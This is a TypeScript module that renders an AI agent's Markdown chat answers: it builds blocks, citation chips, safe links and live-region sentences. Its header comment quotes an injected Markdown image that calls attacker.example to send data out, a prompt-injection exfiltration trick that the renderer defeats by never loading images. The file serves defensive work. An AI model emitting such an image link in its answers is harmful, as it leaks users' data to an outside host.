/**
 * An Ask the agent answer as the page draws it (SAG-09 step 8), without React.
 *
 * - The text is Markdown, read by SPC-05's comment reader (`parseCommentInline`) plus headings, and drawn as elements,
 *   never as HTML: raw HTML shows as the text it is; an image is never loaded, only its alt text shows (so an injected
 *   `![x](https://attacker.example/?q=<data>)` sends nothing out); a link shows its full address and opens only on a
 *   click, in a new tab with `rel="noopener noreferrer"`, and only for `http`, `https` and `mailto` (SPC-15's
 *   `isSafeHref`).
 * - Citations: the server keeps in the text only the markers it made a citation of (`citations[].marker`); each
 *   becomes a chip. While an answer streams its markers are not resolved yet, so they are hidden, as is the fenced
 *   `json` block of its proposals (the server takes it out when the answer ends).
 * - A doc chip leads to the document at the cited heading (`#<slug>`), a kb chip to the project's knowledge files, a
 *   code chip to the file at the commit the turn read: only an `https` (or `http`) address the server made, never
 *   one with `..`.
 * - The live region reads whole sentences, not every piece of text (`sentencesOf`).
 */
import { isSafeHref } from '@nexgile/spec-editor'
import type { AgentChatCitation } from '@nexgile/platform-client'
import { citedLinksAsCitations, codeReferencesAsCitations } from '@nexgile/spec-model/code-reference'
import type { SpecDocKind } from '@nexgile/spec-model/types'
import { boxOf, emphasisOf, parseCommentInline, type CommentInline, type ItemBox } from '../../comments/markdown'
import { knowledgeFilePath, ownDocPath, specPartPath, workItemPath } from '../../paths'

export type AnswerInline = CommentInline | { type: 'citation'; index: number }

/** A list: each item with the list nested under it (GRN-5.1: a feature tree's next level), if any. */
export interface AnswerList {
  type: 'list'
  ordered: boolean
  items: AnswerListItem[]
}
export interface AnswerListItem {
  content: AnswerInline[]
  box: ItemBox
  list: AnswerList | null
}

/** The deepest a list nests: an item indented further stays at this depth (an answer is the model's text). */
export const ANSWER_LIST_MAX_DEPTH = 8

export type AnswerBlock =
  | { type: 'heading'; level: number; content: AnswerInline[] }
  | { type: 'paragraph'; content: AnswerInline[] }
  | AnswerList
  /** A table: its header cells, and rows with as many cells as the header. */
  | { type: 'table'; head: AnswerInline[][]; rows: AnswerInline[][][] }
  /** A fenced block: its language (`mermaid`, …; null without one), and whether its closing fence came (a streaming answer's may not yet). */
  | { type: 'code'; text: string; lang: string | null; closed: boolean }

/** A marker as the prompt asks for it (`[doc:…]`, `[kb:…]`, `[code:…]`, `[item:…]`, `[file:…]`, `[web:…]`), with the space before it. */
const MARKER = /[ \t]*\[(?:doc|kb|code|item|file|web):[^\]\n]{1,600}\]/g
/** Markers alone in backticks or bold, as a model writes some of them: the marks go with them, or they would stand there for nothing. */
const MARKED_MARKER = /[ \t]*(`{1,2}|\*{1,3})(?:[ \t]*\[(?:doc|kb|code|item|file|web):[^\]\n]{1,600}\][,;]?)+[ \t]*\1/g
/** The start of a marker at the very end of streaming text (the rest has not arrived yet). */
const PARTIAL_MARKER = /\[(?:d(?:o(?:c)?)?|k(?:b)?|c(?:o(?:d(?:e)?)?)?|i(?:t(?:e(?:m)?)?)?|f(?:i(?:l(?:e)?)?)?|w(?:e(?:b)?)?)?(?::[^\]\n]{0,600})?$/
/** Backticks or bold opened for a marker that is still arriving (the marker itself is gone by then). */
const PARTIAL_MARKS = /(^|[ \t])(?:`{1,2}|\*{1,3})$/
/** A link opened for a marker that is still arriving (`[line 41](`, the marker itself is gone by then). */
const PARTIAL_LINK = /\[([^[\]\n]{0,300})\]\([ \t]*<?$/
/** The same for a document's link (`#[[file:…`). */
const PARTIAL_REFERENCE = /[ \t]*#\[(?:\[(?:[^\]\n]{0,600}\]?)?)?$/
/** Placeholders for citations inside the text while it is read (never typed by anyone: a NUL). */
const SLOT = /\u0000(\d{1,3})\u0000/g

/**
 * What of an answer's text shows: a streaming answer without its markers, a marker still arriving, and its proposals
 * block (from a ```json fence on); a finished answer as the server stored it.
 */
export function visibleAnswerText(text: string, streaming: boolean): string {
  if (!streaming) return text
  let out = text
  const fence = out.search(/(^|\n)\s{0,3}```json\b/)
  if (fence !== -1) out = out.slice(0, fence)
  // a marker goes with the space before it, so "asked [doc:…]." reads "asked."
  return codeReferencesAsCitations(out)
    .replace(PARTIAL_REFERENCE, '')
    .replace(MARKED_MARKER, '')
    .replace(MARKER, '')
    .replace(PARTIAL_MARKER, '')
    .replace(PARTIAL_MARKS, '$1')
    .replace(PARTIAL_LINK, '$1')
    .replace(/[ \t]+\n/g, '\n')
}

const HEADING = /^\s{0,3}(#{1,6})\s+(.*?)\s*#*\s*$/
const BULLET = /^\s{0,3}[-*+]\s+(.*)$/
const NUMBERED = /^\s{0,3}\d{1,9}[.)]\s+(.*)$/
/** The line under a table's header: `| --- | :--: |`, with or without the outer bars. */
const TABLE_RULE = /^\s{0,3}\|?\s*:?-+:?\s*(?:\|\s*:?-+:?\s*)*\|?\s*$/
/** Stands for an escaped bar (`\|`) while a row is split into its cells. */
const BAR = '\u0001'
/** A list item at any indent: its indent, its marker and its text. */
const ITEM = /^([ \t]*)([-*+]|\d{1,9}[.)])[ \t]+(.*)$/

/**
 * The list that starts at `lines[start]` (an item indented at most 3 spaces) and the index after it. An item indented
 * at least 2 more than the items of its level nests under the item before it (two spaces a level, as a feature tree is
 * written; four work too); one indented less goes back to the level it lines up with. The list ends at the first line
 * that is not an item, or at an item of the other kind (numbered or not) at the first level.
 */
function listFrom(lines: readonly string[], start: number): { list: AnswerList; next: number } {
  const indentOf = (raw: string) => raw.replace(/\t/g, '    ').length
  const first = ITEM.exec(lines[start]!)!
  const root: AnswerList = { type: 'list', ordered: /\d/.test(first[2]!), items: [] }
  const stack: Array<{ indent: number; list: AnswerList }> = [{ indent: indentOf(first[1]!), list: root }]
  let i = start
  for (; i < lines.length; i++) {
    const m = ITEM.exec(lines[i]!)
    if (!m) break
    const indent = indentOf(m[1]!)
    const ordered = /\d/.test(m[2]!)
    while (stack.length > 1 && indent < stack.at(-1)!.indent - 1) stack.pop()
    let level = stack.at(-1)!
    const last = level.list.items.at(-1)
    if (indent >= level.indent + 2 && last && stack.length < ANSWER_LIST_MAX_DEPTH) {
      last.list ??= { type: 'list', ordered, items: [] }
      level = { indent, list: last.list }
      stack.push(level)
    } else if (stack.length === 1 && ordered !== root.ordered) break
    const { box, words } = boxOf(m[3]!)
    level.list.items.push({ content: inline(words), box, list: null })
  }
  return { list: root, next: i }
}

/** The cells of a line of a table, without the outer bars; `\|` is a bar inside a cell. */
function cellsOf(line: string): string[] {
  return line
    .replaceAll('\\|', BAR)
    .trim()
    .replace(/^\||\|$/g, '')
    .split('|')
    .map((cell) => cell.replaceAll(BAR, '|').trim())
}

/** Whether a table starts at `lines[at]`: a line with bars over a rule of as many columns. */
function tableAt(lines: readonly string[], at: number): boolean {
  const [line, rule] = [lines[at]!, lines[at + 1]]
  return line.includes('|') && rule !== undefined && rule.includes('|') && TABLE_RULE.test(rule) && cellsOf(line).length === cellsOf(rule).length
}

function inline(text: string): AnswerInline[] {
  const out: AnswerInline[] = []
  for (const part of parseCommentInline(text)) {
    // a citation's placeholder stays whole in a text part (the reader never splits a NUL); one inside bold, italic,
    // code or a link's words comes right after that part
    if (part.type !== 'text') {
      const words = part.type === 'strong' || part.type === 'em' || part.type === 'code' || part.type === 'link' ? part.text : ''
      const inside = [...words.matchAll(SLOT)].map((m) => Number(m[1]))
      const rest = inside.length > 0 ? words.replace(SLOT, '') : words
      // a citation the model put in backticks or bold is the whole of that part: nothing of it is left to draw
      if (inside.length === 0) out.push(part)
      else if (rest.trim() !== '' || part.type === 'link') out.push(part.type === 'strong' || part.type === 'em' ? emphasisOf(part.type, rest) : ({ ...part, text: rest } as CommentInline))
      for (const index of inside) out.push({ type: 'citation', index })
      continue
    }
    let at = 0
    for (const m of part.text.matchAll(SLOT)) {
      if (m.index! > at) out.push({ type: 'text', text: part.text.slice(at, m.index) })
      out.push({ type: 'citation', index: Number(m[1]) })
      at = m.index! + m[0].length
    }
    if (at < part.text.length) out.push({ type: 'text', text: part.text.slice(at) })
  }
  return out
}

/** An answer's text as blocks, its citations' markers as `citation` parts (by their index in `citations`). */
export function answerBlocks(text: string, citations: readonly Pick<AgentChatCitation, 'marker'>[] = []): AnswerBlock[] {
  // a NUL typed by anyone is dropped, so only the placeholders below are read as citations (and the bar's of a table)
  // an answer that was stored before the server read a link to a citation as that citation still has the link
  let body = citedLinksAsCitations(text.replace(/\r\n?/g, '\n').replace(/[\u0000\u0001]/g, ''))
  citations.forEach((c, i) => {
    if (c.marker) body = body.split(c.marker).join(`\u0000${i}\u0000`)
  })
  const lines = body.split('\n')
  const blocks: AnswerBlock[] = []
  let paragraph: string[] = []
  const flush = () => {
    if (paragraph.length > 0) blocks.push({ type: 'paragraph', content: inline(paragraph.join('\n')) })
    paragraph = []
  }
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]!
    if (/^\s{0,3}```/.test(line)) {
      flush()
      const lang = /^\s{0,3}```\s*([A-Za-z][\w-]*)/.exec(line)?.[1]?.toLowerCase() ?? null
      const code: string[] = []
      i++
      while (i < lines.length && !/^\s{0,3}```\s*$/.test(lines[i]!)) code.push(lines[i++]!)
      blocks.push({ type: 'code', text: code.join('\n').replace(SLOT, ''), lang, closed: i < lines.length })
      continue
    }
    if (tableAt(lines, i)) {
      flush()
      const head = cellsOf(line).map(inline)
      const rows: AnswerInline[][][] = []
      for (i += 2; i < lines.length && lines[i]!.includes('|'); i++) {
        const row = cellsOf(lines[i]!)
        rows.push(head.map((_, column) => inline(row[column] ?? '')))
      }
      i--
      blocks.push({ type: 'table', head, rows })
      continue
    }
    const heading = HEADING.exec(line)
    if (heading) {
      flush()
      blocks.push({ type: 'heading', level: heading[1]!.length, content: inline(heading[2]!) })
      continue
    }
    const bullet = BULLET.exec(line)
    const numbered = bullet ? null : NUMBERED.exec(line)
    if (bullet || numbered) {
      flush()
      const { list, next } = listFrom(lines, i)
      blocks.push(list)
      i = next - 1
      continue
    }
    if (line.trim() === '') flush()
    else paragraph.push(line)
  }
  flush()
  return blocks
}

/** AGT-8: the site of a web citation, without `www.`; null when the address does not parse. */
export function webHost(url: string): string | null {
  try {
    return new URL(url).hostname.replace(/^www\./, '') || null
  } catch {
    return null
  }
}

/** Where a page of the project is (the address of the page the chat is on). */
export interface ChatPlace {
  orgSlug: string
  projectKey: string
}

/** Where a citation leads, or null (its chip then is text only). */
export function citationHref(c: AgentChatCitation, place: ChatPlace | null): string | null {
  if (c.kind === 'code') {
    // the server made it from a repository connected to the project; checked again here
    if (!/^https?:\/\//i.test(c.url) || !isSafeHref(c.url) || c.url.includes('/../') || c.path.split('/').includes('..')) return null
    return c.url
  }
  // AGT-4.2: a file the person attached to the chat (its chip names it; the chat panel opens it)
  if (c.kind === 'file') return null
  // AGT-8: a web page the answer's tools listed or read (the server kept only those); checked again here
  if (c.kind === 'web') return /^https?:\/\//i.test(c.url) && isSafeHref(c.url) ? c.url : null
  if (!place) return null
  // TRC-6: the sentence it rests on, in the version that was read
  if (c.kind === 'kb') return knowledgeFilePath(place.orgSlug, place.projectKey, c.fileId, c)
  // AGT-1: a work item of the chat's project
  if (c.kind === 'item') return workItemPath(place.orgSlug, place.projectKey, c.key)
  const hash = c.blockId ? `#${encodeURIComponent(c.blockId)}` : ''
  const ofSpec = c.specSlug ? specPartPath(place.orgSlug, place.projectKey, c.specSlug, { kind: c.documentKind, documentId: c.documentId }) : null
  if (ofSpec) return `${ofSpec}${hash}`
  if (c.documentName) return `${ownDocPath(place.orgSlug, place.projectKey, { kind: c.documentKind, name: c.documentName })}${hash}`
  return null
}

/**
 * A chip's words: the document and its heading, the knowledge file and its section, the file and its line, the work
 * item's key and title, or the web page's title and its site (so the chip says where it leads).
 */
export function citationLabel(c: AgentChatCitation): string {
  if (c.kind === 'web') {
    const host = webHost(c.url)
    return !host || c.title === host ? (host ?? c.url) : `${c.title} · ${host}`
  }
  // RPO-10: a file of a release says which release: the same file is another one today
  if (c.kind === 'code') return `${c.repository}/${c.path}${c.line ? `:${c.line}` : ''}${c.release ? ` · ${c.release}` : ''}`
  if (c.kind === 'kb') return c.section ? `${c.title} › ${c.section}` : c.title
  if (c.kind === 'item') return `${c.key} ${c.title}`
  if (c.kind === 'file') return c.name
  const doc = c.specName ? `${c.specName} › ${c.title}` : c.title
  return c.blockId ? `${doc} › ${c.heading ?? c.blockId}` : doc
}

/**
 * The whole sentences of an answer's text, as plain words, for the live region: while it streams, the last one
 * counts only once a sentence end follows it; once it ended, all of it.
 */
export function sentencesOf(text: string, done: boolean): string[] {
  const plain = text
    .replace(/```[\s\S]*?(```|$)/g, ' ')
    // a table is read row by row: its rule is nothing to read, and a row ends like a sentence
    .replace(/^[ \t]*\|[ \t:|-]+\|[ \t]*$/gm, ' ')
    .replace(/^[ \t]*\|(.+)\|[ \t]*$/gm, (_, row: string) => `${row.split('|').map((cell) => cell.trim()).filter(Boolean).join(', ')}. `)
    .replace(/!\[([^\]\n]*)\]\([^)\n]*\)/g, '$1')
    .replace(/\[([^\]\n]+)\]\([^)\n]*\)/g, '$1')
    .replace(/[#*`>_]+/g, ' ')
    .replace(/\s+/g, ' ')
    .trim()
  const out: string[] = []
  const re = /(?:[^.!?]|[.!?](?!\s|$))+[.!?]+(?=\s|$)/g
  let end = 0
  for (const m of plain.matchAll(re)) {
    // while streaming, a sentence at the very end may still go on ("1." of "1.5")
    if (!done && m.index! + m[0].length === plain.length) break
    out.push(m[0].trim())
    end = m.index! + m[0].length
  }
  if (done && end < plain.length && plain.slice(end).trim()) out.push(plain.slice(end).trim())
  return out
}
